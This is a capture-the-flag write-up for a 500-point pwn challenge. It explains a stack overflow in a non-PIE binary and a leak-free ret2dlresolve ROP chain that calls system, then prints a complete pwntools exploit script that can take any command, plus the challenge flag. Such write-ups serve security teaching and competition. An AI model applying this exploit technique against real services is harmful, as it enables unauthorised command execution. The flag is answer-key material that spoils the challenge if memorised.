===============================================================================
RUET CTF 2026 Preliminary - Oracle's Table Writeup
Category: Pwn
Points: 500
Challenge Author: DOCTOR_STRANGE
===============================================================================

CHALLENGE DESCRIPTION:
----------------------
The Oracle resolves names but provides no information leaks. The goal is to make it perform a command without relying on its output as an oracle.

FILES PROVIDED:
---------------
- `files/public.zip` — contains the `oracle` ELF and the Ubuntu 22.04 loader/libc.
- `exploit.py` — complete exploit script, also included below.

SOLUTION:
---------

1. FIND THE OVERFLOW

   `petition` reserves `0x48` bytes on the stack and calls `read(0, rsp, 0x200)`. The saved return address is therefore overwritten after `0x48` bytes. The binary is non-PIE, has no stack canary, and includes `pop rdi; ret`, `pop rsi; ret`, and `pop rdx; ret` gadgets at fixed addresses.

2. RESOLVE AND CALL `system` WITHOUT A LEAK

   `system` is not imported by the binary, so the exploit uses `ret2dlresolve`. The first ROP stage reads forged dynamic-linker metadata into writable memory at `0x404500`. The fake relocation resolves `system("cat flag.txt")`; a second fake relocation resolves `exit(0)` so the process exits cleanly after printing the flag.

   The first stage is kept short (208 bytes). Padding it to the full `0x200` read size overwrites adjacent process state. A single `ret` gadget (`0x4011b7`) before each resolver call keeps the stack aligned for the target libc. After sending stage one, the script pauses briefly so the process reaches the second `read`, then sends the 328-byte resolver data.

3. RUN THE EXPLOIT

   From this challenge directory, extract the handout and run the script against the service:

   ```bash
   unzip -oq files/public.zip -d files/extracted
   python3 exploit.py REMOTE
   ```

   Complete exploit script:

   ```python
   #!/usr/bin/env python3
   from pwn import *
   from pathlib import Path

   HERE = Path(__file__).resolve().parent
   PUB = HERE / "files" / "extracted" / "public"
   context.binary = elf = ELF(str(PUB / "oracle"), checksec=False)
   context.arch = "amd64"
   context.log_level = args.LOG or "info"

   HOST = "chal.ctfruetcsefest2k27.site"
   PORT = 31602
   DATA = 0x404500
   EXIT_DATA = 0x404600
   OFFSET = 0x48


   def build_payload(command: bytes):
       dl = Ret2dlresolvePayload(
           elf, symbol="system", args=[command], data_addr=DATA
       )
       dl_exit = Ret2dlresolvePayload(
           elf, symbol="exit", args=[0], data_addr=EXIT_DATA
       )
       resolver_data = dl.payload.ljust(EXIT_DATA - DATA, b"\0") + dl_exit.payload

       rop = ROP(elf)
       rop.read(0, dl.data_addr, len(resolver_data))
       rop.raw(0x4011b7)  # ret: align the system call for Ubuntu libc
       rop.ret2dlresolve(dl)
       rop.raw(0x4011b7)
       rop.ret2dlresolve(dl_exit)

       first = b"A" * OFFSET + rop.chain()
       if len(first) > 0x200:
           raise ValueError(f"stage one too large: {len(first)}")
       return first, resolver_data


   def start():
       if args.REMOTE:
           return remote(HOST, PORT)
       pub = str(PUB)
       loader = os.path.join(pub, "ld-linux-x86-64.so.2")
       binary = os.path.join(pub, "oracle")
       return process([loader, "--library-path", pub, binary], cwd=pub)


   def main():
       command = args.CMD.encode() if args.CMD else b"cat flag.txt"
       first, second = build_payload(command)
       io = start()
       io.recvuntil(b"petition> ")
       io.send(first)
       sleep(0.15)
       io.send(second)
       io.shutdown("send")
       print(io.recvall(timeout=4).decode("utf-8", "replace"), end="")


   if __name__ == "__main__":
       main()
   ```

TOOLS USED:
-----------
- `checksec`, `objdump`, and `readelf`
- pwntools (`ELF`, `ROP`, and `Ret2dlresolvePayload`)
- Local execution with the supplied Ubuntu 22.04 loader/libc

FLAG:
-----
`RUETCTF{7H3_Or4Cle_re5OIvED_sYS73M_W1tHoUT_4_S1ng1e_134K}`
